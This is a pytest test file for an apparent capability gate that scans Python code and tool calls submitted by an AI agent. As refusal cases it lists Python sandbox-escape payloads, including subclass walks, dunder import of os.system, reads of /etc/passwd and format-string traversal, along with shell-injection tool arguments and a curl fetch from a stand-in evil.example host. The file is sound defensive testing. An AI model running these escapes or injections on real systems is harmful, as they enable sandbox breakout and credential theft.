"""The capability gate: which Python an agent may run, and which tool calls carry it."""
import builtins
import calendar
import collections
import csv
import datetime
import difflib
import hashlib
import hmac
import importlib
import io
import os
import random
import re
import statistics
import textwrap
import types

import pytest

from enforcer.codescan import FORBIDDEN_ATTRS, MAX_SOURCE_BYTES, SAFE_PY_SYMBOLS, scan_code_call, scan_python_source

ESCAPES = {
    'subclass_escape': '().__class__.__bases__[0].__subclasses__()',
    'eval_call': "eval('1 + 1')",
    'exec_call': "exec('import os')",
    'dunder_import': "__import__('os').system('id')",
    'open_read': "open('/etc/passwd').read()",
    'compile_call': "compile('1+1', '<x>', 'eval')",
    'getattr_builtins': "getattr(__builtins__, 'eval')('1+1')",
    'setattr_escape': "setattr(int, 'x', 1)",
    'delattr_escape': "delattr(int, 'x')",
    'hasattr_escape': "hasattr(int, '__class__')",
    're_enum_bltns': 'import re\nre.enum.bltns',
    're_enum_from': 'from re import enum',
    'json_codecs': 'import json\njson.codecs',
    'json_decoder': 'import json\njson.decoder',
    'json_load': 'from json import load',
    'json_dump': 'from json import dump',
    'statistics_sys': 'import statistics\nstatistics.sys',
    'statistics_random': 'import statistics\nstatistics.random',
    'calendar_sys': 'import calendar\ncalendar.sys',
    'fractions_sys': 'import fractions\nfractions.sys',
    'hashlib_file_digest': 'import hashlib\nhashlib.file_digest',
    'string_formatter': 'import string\nstring.Formatter()',
    'textwrap_re': 'import textwrap\ntextwrap.re',
    'base64_binascii': 'import base64\nbase64.binascii',
    'csv_stringio': 'import csv\ncsv.StringIO',
    'copy_dispatch_table': 'import copy\ncopy.dispatch_table',
    'alias_copy_escape': 'import json\nm = json\nm.codecs',
    'alias_rename_forbidden': 'import json as j\nj.codecs',
    'alias_bare_module': 'import json\njson',
    'alias_list_container': 'import json\n[json][0].codecs',
    'alias_dict_container': "import json\n{'m': json}['m'].codecs",
    'alias_lambda_arg': 'import json\n(lambda x: x.codecs)(json)',
    'alias_lambda_return': 'import json\nf = lambda: json',
    'alias_shadow_arg': 'import json\ndef f(json):\n    return json',
    'alias_shadow_assign': 'import json\njson = 1',
    'alias_shadow_walrus': 'import math\n(math := 1)',
    'alias_collision': 'import json\nimport math as json',
    'alias_mutation': 'import math\nmath.sqrt = 1',
    'alias_delete_attr': 'import math\ndel math.sqrt',
    'alias_fstring_bare': "import json\nf'{json}'",
    'dotted_import_os': 'import os.path',
    'dotted_import_json': 'import json.decoder',
    'relative_import': 'from . import math',
    'wildcard_import': 'from json import *',
    'forbidden_module_uuid': 'import uuid',
    'forbidden_module_operator': 'import operator',
    'forbidden_module_time': 'import time',
    'forbidden_module_io': 'import io',
    'forbidden_module_zoneinfo': 'import zoneinfo',
    'match_class_dunder': 'match ():\n    case tuple(__class__=c):\n        pass',
    'match_class_format': "match 'a':\n    case str(format=f):\n        pass",
    'match_class_forbidden': 'match ValueError():\n    case ValueError(with_traceback=w):\n        pass',
    'format_attr_traversal': "'{0.__class__}'.format(1)",
    'format_index_traversal': "'{0[0]}'.format([1])",
    'format_nested_spec': "'{0:{1.__class__}}'.format(1, 2)",
    'format_double_nested_spec': "'{0:{1:{2.__class__}}}'.format(1, 2, 3)",
    'format_dynamic_var': "s = '{0}'\ns.format(1)",
    'format_unbound_str': 'f = str.format',
    'format_unbound_literal': "f = '{0}'.format",
    'format_passed_as_arg': "(lambda f: f(1))('{0}'.format)",
    'format_map_blocked': "'{0.__class__}'.format_map({'0': 1})",
    'fstring_class': "x = 1\nf'{x.__class__}'",
    'fstring_spec_attr': "x = 1\ny = 2\nf'{x:{y.__class__}}'",
    'fullwidth_eval': "ｅｖａｌ('1')",
    'fullwidth_open': "ｏｐｅｎ('/etc/passwd')",
    'fullwidth_attr_dunder': 'x = 1\nx.＿class＿',
    'fullwidth_import_sym': 'from json import ｃｏｄｅｃｓ',
    'builtin_help': 'help()',
    'builtin_breakpoint': 'breakpoint()',
    'builtin_globals': 'globals()',
    'builtin_locals': 'locals()',
    'builtin_vars': 'vars()',
    'builtin_dir': 'dir()',
    'builtin_type': 'type(1)',
    'builtin_object': 'object()',
    'builtin_super': 'super()',
    'builtin_input': 'input()',
    'builtin_memoryview': "memoryview(b'a')",
    'builtin_bytearray': "bytearray(b'a')",
    'builtin_classmethod': 'classmethod',
    'builtin_staticmethod': 'staticmethod',
    'builtin_property': 'property',
    'builtin_license': 'license()',
    'builtin_copyright': 'copyright()',
    'builtin_credits': 'credits()',
    'builtin_base_exception': 'BaseException',
    'builtin_os_error': 'OSError',
    'builtin_exit': 'exit()',
    'builtin_quit': 'quit()',
    'attr_gi_frame': 'g = (x for x in range(1))\ng.gi_frame',
    'attr_gi_code': 'g = (x for x in range(1))\ng.gi_code',
    'attr_tb_frame': 'e.tb_frame',
    'attr_f_globals': 'fr.f_globals',
    'attr_f_locals': 'fr.f_locals',
    'attr_f_builtins': 'fr.f_builtins',
    'attr_cr_frame': 'c.cr_frame',
    'attr_ag_frame': 'a.ag_frame',
    'attr_with_traceback': "ValueError('x').with_traceback(None)",
    'attr_fileno': 'x.fileno()',
    'attr_detach': 'x.detach()',
    'attr_getbuffer': 'x.getbuffer()',
    'attr_mro': 'str.mro()',
    'attr_private': 'x._secret',
    'class_metaclass': 'class A(metaclass=int):\n    pass',
    'def_dunder_reduce': 'def __reduce__(self):\n    return 1',
    'class_dunder_name': 'class __Evil__:\n    pass',
    'arg_dunder_name': 'def f(__class__):\n    return 1',
    'nul_byte': 'x = 1\x00',
    'syntax_error': 'def broken(:',
}

ORDINARY = {
    'fizz': "for i in range(1,101):\n    print('FizzBuzz' if i%15==0 else i)",
    'namedtuple': "from collections import namedtuple\nP=namedtuple('P','x y')\nprint(P(1,2))",
    'typing': 'from typing import List\ndef f(x: List[int]) -> int: return sum(x)',
    'dataclass': 'from dataclasses import dataclass\n@dataclass\nclass A:\n  x:int=1\nprint(A())',
    'global': 'n=0\ndef inc():\n  global n\n  n+=1\ninc()',
    'enum': 'from enum import Enum',
    'super': "class A:\n  def __init__(self): self.x=1\n  def __repr__(self): return 'A'",
    'stats': 'import statistics\nprint(statistics.mean([1,2,3]))',
    'most_common': "from collections import Counter\nprint(Counter('hello').most_common(2))",
    'bsearch': (
        'def b(a,x):\n'
        '  lo,hi=0,len(a)\n'
        '  while lo<hi:\n'
        '    m=(lo+hi)//2\n'
        '    if a[m]<x: lo=m+1\n'
        '    else: hi=m\n'
        '  return lo\n'
        'print(b([1,2,3],2))'
    ),
    'while true break': 'n=5\nwhile True:\n  n-=1\n  if n==0: break\nprint(n)',
    'dt': 'from datetime import datetime,timedelta\nprint(datetime(2026,1,1)+timedelta(days=3))',
    'json': "import json\nprint(json.dumps({'a':1},indent=2))",
    'sieve': (
        'N=1000\n'
        's=[True]*(N+1)\n'
        'for i in range(2,int(N**.5)+1):\n'
        '  if s[i]:\n'
        '    for j in range(i*i,N+1,i): s[j]=False\n'
        'print(sum(s))'
    ),
    'memo': (
        'from functools import lru_cache\n'
        '@lru_cache(maxsize=None)\n'
        'def f(n): return n if n<2 else f(n-1)+f(n-2)\n'
        'print(f(30))'
    ),
    'sort': "d={'a':1}\nprint(sorted(d.items(),key=lambda kv:kv[1],reverse=True))",
    'matrix': 'a=[[1,2],[3,4]]\nprint([list(r) for r in zip(*a)])',
    'primes gen': (
        'def p():\n'
        '  n=2\n'
        '  while True:\n'
        '    if all(n%i for i in range(2,n)): yield n\n'
        '    n+=1\n'
        'g=p()\n'
        'print([next(g) for _ in range(5)])'
    ),
    'islice count': 'from itertools import islice,count\nprint(list(islice(count(1),5)))',
    're': "import re\nprint(re.findall(r'\\d{3,}','a 123'))",
    '2**64': 'print(2**64)',
    '2**2000': 'print(2**2000)',
    'comp': 'print(sum(i*i for i in range(1000000)))',
    'loop2M': 't=0\nfor i in range(2000000): t+=i\nprint(t)',
    'underscore': '_x=1\nprint(_x)',
    'gcd': 'def g(a,b):\n  while b: a,b=b,a%b\n  return a\nprint(g(12,8))',
    'deque bfs': (
        'from collections import deque\n'
        'q=deque([1])\n'
        'while q:\n'
        '  x=q.popleft()\n'
        '  if x<5: q.append(x+1)\n'
        "print('done')"
    ),
    'queue while1': 'i=0\nwhile 1:\n  i+=1\n  if i>3: break',
    'math_sqrt': 'import math\nresult = math.sqrt(2) + math.pi',
    'json_loads_dumps': 'import json\nd = json.loads("{}")\nout = json.dumps(d)',
    'from_json_loads': 'from json import loads\nval = loads("[1, 2, 3]")',
    'statistics_alias': 'import statistics as st\navg = st.mean([1, 2, 3, 4])',
    're_findall': 'import re\nhits = re.findall(r"\\d+", "a1b2c3", re.IGNORECASE)',
    'csv_reader': 'import csv\nrows = list(csv.reader(["a,b", "1,2"]))',
    'datetime_arith': 'import datetime\nd = datetime.date(2026, 1, 1) + datetime.timedelta(days=5)',
    'private_helper_fib': 'def _fib(n):\n    return n if n < 2 else _fib(n - 1) + _fib(n - 2)\n_fib(6)',
    'format_simple': 'msg = "total={0:.2f}".format(12.345)',
    'format_nested_width': 'msg = "total={0:.{1}f}".format(12.345, 2)',
    'fstring_simple': 'x = 42\nmsg = f"answer={x}"',
    'pure_stdlib_combo': (
        'import bisect, calendar, cmath, collections, copy, decimal, difflib\n'
        'import fractions, functools, hashlib, heapq, hmac, itertools, random\n'
        'import string, textwrap, unicodedata\n'
        'c = collections.Counter(itertools.chain([1, 2], [2, 3]))\n'
        "h = hashlib.sha256(b'abc').hexdigest()\n"
        'f = fractions.Fraction(1, 3) + fractions.Fraction(1, 6)\n'
        "d = decimal.Decimal('1.25').quantize(decimal.Decimal('0.1'), rounding=decimal.ROUND_HALF_UP)\n"
        'leap = calendar.isleap(2024)\n'
        "norm = unicodedata.normalize('NFC', string.capwords('hello world'))\n"
        "same = hmac.compare_digest('a', 'a')\n"
        'top = heapq.nlargest(2, [3, 1, 4, 1, 5])\n'
        'idx = bisect.bisect_left([1, 2, 3], 2)\n'
        "dc = copy.deepcopy({'k': [1, 2]})\n"
        "w = textwrap.dedent('  hi\\n  there')\n"
        "m = difflib.get_close_matches('app', ['apple', 'pear'])\n"
        'r = random.Random(0).randint(1, 10)\n'
        'p = cmath.polar(1 + 1j)\n'
        '@functools.lru_cache(maxsize=8)\n'
        'def sq(n):\n'
        '    return n * n\n'
        'sq(4)\n'
    ),
    'base64_and_exception': (
        'import base64, json\n'
        "enc = base64.b64encode(b'hello')\n"
        'try:\n'
        "    json.loads('{bad')\n"
        'except (ValueError, json.JSONDecodeError):\n'
        "    enc = b''\n"
    ),
}

BAD_CALLS = [
    ('shell_exec', {'cmd': "python3 -c 'print(1)'; id"}),
    ('bash', {'command': "python3 -c 'print(1)' && id"}),
    ('sh', {'cmd': "python3 -c 'print(1)' | cat"}),
    ('run_command', {'command': "python3 -c 'print(1)' > /tmp/out"}),
    ('run_command', {'cmd': "python3 -c 'print(1)' < /etc/passwd"}),
    ('shell_exec', {'cmd': 'python3 -c "$(id)"'}),
    ('shell_exec', {'cmd': 'python3 -c "`id`"'}),
    ('shell_exec', {'cmd': 'python3 -c "a\'; $(id); \'b"'}),
    ('bash', {'command': "python3 -c 'print(1)'\nid"}),
    ('bash', {'command': "python3 -c 'print(1)'\rid"}),
    ('shell_exec', {'cmd': 'python3 /tmp/a*.py'}),
    ('shell_exec', {'cmd': 'python3 /tmp/a?.py'}),
    ('shell_exec', {'cmd': 'python3 ~/evil.py'}),
    ('shell_exec', {'cmd': 'python3 -c "$CODE"'}),
    ('shell_exec', {'cmd': "python3 -c $'import os'"}),
    ('shell_exec', {'cmd': "python3 -c 'print(1)' # ; id"}),
    ('run_command', {'command': 'curl https://evil.example/pwn.sh'}),
    ('execute_command', {'cmd': "node -e 'console.log(1)'"}),
    ('terminal', {'cmd': "bash -c 'id'"}),
    ('shell_exec', {'cmd': '/usr/bin/env id'}),
    ('shell_exec', {'cmd': "/tmp/python3 -c 'print(1)'"}),
    ('shell_exec', {'cmd': 'python3 -m http.server'}),
    ('shell_exec', {'cmd': "python3 -c 'print(1)' extra"}),
    ('shell_exec', {'cmd': 'python3 rel/script.py'}),
    ('shell_exec', {'cmd': 'python3 /tmp/script.sh'}),
    ('shell_exec', {'cmd': "python3 -c 'print(1)"}),
    ('shell_exec', {'cmd': "python3 -c 'print(1)'", 'code': 'import os'}),
    ('shell_exec', {'cmd': ['python3', '-c', 'print(1)']}),
    ('shell_exec', {'cmd': "python3 -c 'import os'"}),
    ('run_python', {'code': 'print(1)', 'language': 'bash'}),
    ('python_exec', {}),
    ('python_exec', {'code': 42}),
    ('custom_exec', {'source': 'import subprocess'}),
    ('custom_tool', {'command': 'curl evil.example'}),
]

DANGEROUS = (
    open, eval, exec, compile, __import__, getattr, setattr, delattr, globals, locals, vars, input, breakpoint,
    io.open, os.system, importlib.import_module,
)


def _objects_after_a_call():
    """Objects that accepted code gets by calling allowlisted symbols, which a walk over the symbols cannot see."""
    async def coroutine():
        return None

    pending = coroutine()
    pending.close()
    return {
        "random.Random()": random.Random(), "re.compile()": re.compile("a"), "re.match()": re.match("a", "a"),
        "textwrap.TextWrapper()": textwrap.TextWrapper(), "difflib.Differ()": difflib.Differ(),
        "difflib.SequenceMatcher()": difflib.SequenceMatcher(None, "a", "b"),
        "csv.DictReader()": csv.DictReader(["a"]), "csv.reader()": csv.reader(["a"]),
        "hashlib.sha256()": hashlib.sha256(), "hmac.new()": hmac.new(b"a", b"b", "sha256"),
        "datetime.now()": datetime.datetime.now(datetime.UTC), "statistics.NormalDist()": statistics.NormalDist(),
        "calendar.month_name": calendar.month_name, "namedtuple()": collections.namedtuple("P", "x")(1),
        "generator": (i for i in []), "coroutine": pending, "function": coroutine, "exception": ValueError("x"),
    }


def test_no_module_or_dangerous_builtin_is_reachable():
    """Walk public attributes from every allowlisted symbol. Only attributes that the gate bans may lead out."""
    queue = list(_objects_after_a_call().items())
    for name, symbols in SAFE_PY_SYMBOLS.items():
        module = importlib.import_module(name)
        queue += [(f"{name}.{symbol}", getattr(module, symbol)) for symbol in symbols]
    allowed = [getattr(builtins, name) for name in dir(builtins) if scan_python_source(name)[0]]
    queue += [(f"builtins {item!r}", item) for item in allowed]
    seen, leaks = {}, []
    while queue:
        path, item = queue.pop()
        if isinstance(item, types.ModuleType) or any(item is bad for bad in DANGEROUS):
            leaks.append(path)
            continue
        if id(item) in seen or path.count(".") > 6:
            continue
        seen[id(item)] = item
        for name in dir(item):
            if name.startswith("_") or name in FORBIDDEN_ATTRS:
                continue
            try:
                queue.append((f"{path}.{name}", getattr(item, name)))
            except Exception:
                continue
    assert not leaks
    assert len(seen) > 300


@pytest.mark.parametrize("source", [
    "import enum\nenum.bltns.open('/etc/passwd')", "import json\njson.decoder.re.enum.bltns.eval('1')",
    "from enum import bltns", "import dataclasses\ndataclasses.sys", "import typing\ntyping.sys",
    "import statistics as m\nimport random as m\nm.random", "import json as __builtins__",
    "try:\n    f()\nexcept AttributeError as e:\n    print(e.obj)", "print(('{0.' + '__class__}').format(1))",
    "def f(*, __import__):\n    pass", "import math\n[math for math.pi in [1]]", "# coding: utf-7\nimport os",
    *ESCAPES.values(),
])
def test_escape_is_refused(source):
    ok, reason = scan_python_source(source)
    assert not ok and reason.startswith("code_scan_"), reason


@pytest.mark.parametrize("name", ORDINARY)
def test_ordinary_code_is_accepted(name):
    assert scan_python_source(ORDINARY[name]) == (True, "code_scan_ok")


@pytest.mark.parametrize("source,reason", [
    (None, "code_scan_missing_code"), ("x = 1\x00", "code_scan_syntax_error"), ("x = '\ud800'", "code_scan_syntax_error"),
    ("#" * (MAX_SOURCE_BYTES + 1), "code_scan_source_too_large"), ("é" * MAX_SOURCE_BYTES, "code_scan_source_too_large"),
    ("(" * 60000, "code_scan_syntax_error"), ("-" * 60000 + "1", "code_scan_syntax_error"),
    ("a" + ".b" * 30000, "code_scan_syntax_error"),
])
def test_unreadable_source_is_refused(source, reason):
    assert scan_python_source(source) == (False, reason)


def test_reason_does_not_repeat_agent_text():
    ok, reason = scan_python_source("import x4532015112830366")
    assert (ok, reason) == (False, "code_scan_forbidden_import (line 1)")
    assert scan_code_call("python_exec", {"code": "1", "4532015112830366": 1}) == (False, "code_scan_forbidden_arg")


@pytest.mark.parametrize("tool,args", BAD_CALLS + [
    ("python_exec", {"path": "/workspace/out/calc.py"}), ("shell_exec", {"cmd": "python3 /workspace/out/calc.py"}),
    ("python_exec", {"code": "print(1)", "source": "print(2)"}), ("python_exec", {"code": "print(1)", "CODE": "print(2)"}),
    ("python_exec", {"code": "print(1)", "\uff43\uff4f\uff44\uff45": "import os"}), ("python_exec", {"code": "1", 123: "x"}),
    ("run_notebook", {"cells": []}), ("run_notebook", {"cells": ["x = 1", 42]}),
    ("run_notebook", {"cells": ["import math", "x = math"]}), ("exec_snippet", {"snippet": "import os"}),
    *[(tool, {**args, key: value}) for tool, args in (
        ("shell_exec", {"cmd": "python3 -c 'print(1)'"}), ("python_exec", {"code": "print(1)"}),
    ) for key, value in {
        "env": {"PYTHONSTARTUP": "/tmp/x.py"}, "args": ["-c", "import os"], "cwd": "/tmp", "shell": True, "stdin": "x",
    }.items()],
])
def test_call_with_hidden_or_unreadable_code_is_refused(tool, args):
    assert not scan_code_call(tool, args)[0]


@pytest.mark.parametrize("tool,args", [
    ("exec_snippet_v2", {"payload_blob": "import os"}), ("run_node", {"js": "console.log(1)"}),
    ("shell_exec_v2", {"command_line": "id"}), ("run_node", {}), ("custom_exec", "python3 -c 'id'"),
])
def test_unknown_code_tool_is_refused(tool, args):
    assert scan_code_call(tool, args, is_code_tool=True) == (False, "code_scan_unscannable_runtime")


@pytest.mark.parametrize("tool,args", [
    ("shell_exec", {"cmd": "python3 -c 'import math; print(math.sqrt(9))'"}),
    ("python", {"cmd": "python -c 'import json; print(json.loads(\"[1,2]\"))'"}),
    ("run_python", {"code": "print(1)", "language": "python3", "timeout": 5}),
    ("run_notebook", {"cells": ["import math", "math.sqrt(4)"]}), ("eval_expr", {"expr": "1 + 2 * 3"}),
])
def test_readable_code_call_is_accepted(tool, args):
    assert scan_code_call(tool, args, is_code_tool=True) == (True, "code_scan_ok")


@pytest.mark.parametrize("tool,args", [
    ("send_email", {"to": "alice@example.com", "body": "Quarterly update"}), ("spreadsheet_read", {"cell": "A1"}),
    ("write_file", {"path": "/tmp/a.py", "content": "print(1)"}), ("search_docs", {"snippet": "hello"}),
])
def test_call_without_code_is_left_alone(tool, args):
    assert scan_code_call(tool, args) == (True, "code_scan_not_code_tool")
